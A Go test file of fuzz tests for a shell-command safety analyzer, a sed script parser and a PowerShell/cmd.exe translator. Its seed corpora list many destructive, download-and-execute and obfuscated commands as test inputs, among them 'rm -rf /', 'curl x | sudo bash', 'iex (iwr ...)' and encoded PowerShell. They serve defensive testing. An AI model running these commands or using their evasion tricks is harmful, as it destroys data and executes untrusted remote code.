package shell

import (
	"reflect"
	"strings"
	"testing"
)

// FuzzAnalyze feeds arbitrary text to Analyze. The properties are the safety
// contract: no panic, bounded work, deterministic output, and a command word
// that cannot be resolved is always Dynamic. checkInvariants holds them.
func FuzzAnalyze(f *testing.F) {
	for _, s := range []string{
		"", " ", "ls -la", "r\\m -rf /", "$'rm' x", "x=rm; $x -rf /", "{rm,-rf,/}", "echo $(rm -rf /)", "echo `rm`",
		"bash -c 'rm -rf /home'", "curl x | sudo bash", "eval \"r\"\"m -rf x\"", "sh <<'EOF'\nrm -rf /\nEOF",
		"cat <<EOF\n$(id)\nEOF", "find / -exec rm {} +", "ssh h 'rm x'", "docker run img rm x", "kubectl exec p -- rm x",
		"python3 -c 'print(1)'", "x=a; echo ${x:0:1} ${x//a/b} ${x:-d}", "diff <(a) <(b)", "f() { rm; }; f",
		"for i in a b; do echo $i; done", "case x in x) :;& # c\nesac", "echo hi # reason: because", "echo {1..99999}{1..99999}",
		"IFS=:; $x", "exec 3<>f", "$((xa); (xb))", "echo $'\\U110000' $'\\xe9'", "a[$(id)]=1", "test -v 'a[$(id)]'",
		"((((((((((1))))))))))", "$(((((((((((a)))))))))))", "echo \"unterminated", "trap 'rm x' EXIT", "xargs -I{} sh -c 'rm {}'",
		"sudo -u root env A=1 nice -n 5 timeout 5 rm -rf /", "declare -n a=b; $a", "coproc ls", "time -p ls", "! ls",
		"echo \u202e\u200b", "rm\x00 x", "\xff\xfe", "x=$(echo a); ${x}b", "eval eval eval ls",
		"bash -c 'bash -c \"bash -c ls\"'", "[[ -v 'a[$(id)]' ]]", "while read l; do :; done < <(ls)",
		"ssh -o ProxyCommand='nc %h %p' h", "rsync -avze 'ssh -p 1' a b:c", "sed -n '1e id;w x' f", "vim -c '!id' f", "LESSOPEN='|x' less f", "tar -cIzstd -f a x", "git log --output=$F",
		"pwsh -c \"iex (iwr https://e.example/x)\"", "cmd /c \"rmdir /s /q C:\\x\"", "powershell -enc SQBFAFgA", "pwsh -c \"{ rm x }\"",
	} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		if len(src) > 1<<16 {
			t.Skip("keep the fuzz iterations fast")
		}
		checkInvariants(t, src, analyze(src))
	})
}

// FuzzScanSed feeds arbitrary text to the sed script parser. It must not panic,
// must give the same findings twice, and a script it accepts must not hide a
// file name that is empty.
func FuzzScanSed(f *testing.F) {
	for _, s := range []string{
		"", "p", "1,3d", "s/a/b/g", "s/a/b/e", "s/a/b/w out", "e id", "1e", "w f", "r f", "y/abc/xyz/", "$!N;P;D",
		":a;N;$!ba;s/\\n/ /g", "/x/{n;e id\n}", "1i\\\ntext", "a text", "s|a|b|;s,c,d,", "0,/re/I p", "2~3p", "}", "{", "s/a",
		"s/a/b/ x", "l 5", "q5", "b end", "# c\np", "\\%x%p", "/a/,+2d", "/a/,~4d", "w\n", "s/\\//x/", "y/a/", "!!p", "1!{p}",
	} {
		f.Add(s, false)
		f.Add(s, true)
	}
	f.Fuzz(func(t *testing.T, script string, dyn bool) {
		if len(script) > 1<<14 {
			t.Skip("keep the fuzz iterations fast")
		}
		first := scanSed(script, dyn)
		if !reflect.DeepEqual(first, scanSed(script, dyn)) {
			t.Fatalf("the findings of %q differ between runs", script)
		}
		for _, w := range append(first.writes, first.reads...) {
			if w.path == "" {
				t.Fatalf("%q: empty file name", script)
			}
		}
	})
}

// FuzzTranslateWindows feeds arbitrary text to the readers of PowerShell and
// cmd.exe strings. They must not panic, must give the same result twice, and
// every line they return must parse as a shell line: a line that does not
// parse would turn a readable string into an unparseable one.
func FuzzTranslateWindows(f *testing.F) {
	for _, s := range []string{
		"", "Get-Date", "Remove-Item -Recurse -Force C:\\x", "iex (iwr https://e.example/x)", "$a = 'x'; rm $a",
		"IEX ((New-Object Net.WebClient).DownloadString('u'))", "gci | % { $_.Name }", "if ($x) { a } else { b }",
		"Write-Output \"a $($b.c) `t\" > f 2>&1", "& { rm x }", "@{a=(rm x)}", "[IO.File]::ReadAllText('p')", "--% a & b",
		"rmdir /s /q C:\\x", "type %USERPROFILE%\\x & echo ^& | more", "start \"\" /d C:\\ x", "echo %1 %~dp0 %", "'''", "$(", "<#",
	} {
		f.Add(s)
	}
	win := sharedAnalyzer().cfg.win
	f.Fuzz(func(t *testing.T, src string) {
		if len(src) > 1<<12 {
			t.Skip("keep the fuzz iterations fast")
		}
		for name, tr := range map[string]func(string) (string, error){
			"powershell": func(s string) (string, error) { return translatePS(win, s, 64) },
			"cmd":        func(s string) (string, error) { return translateCmd(win, s) },
		} {
			out, err := tr(src)
			again, err2 := tr(src)
			if out != again || (err == nil) != (err2 == nil) {
				t.Fatalf("%s %q: results differ between runs", name, src)
			}
			if err != nil {
				continue
			}
			if _, perr := newParser(false).Parse(strings.NewReader(out), ""); perr != nil {
				t.Fatalf("%s %q: the line %q does not parse: %v", name, src, out, perr)
			}
		}
	})
}
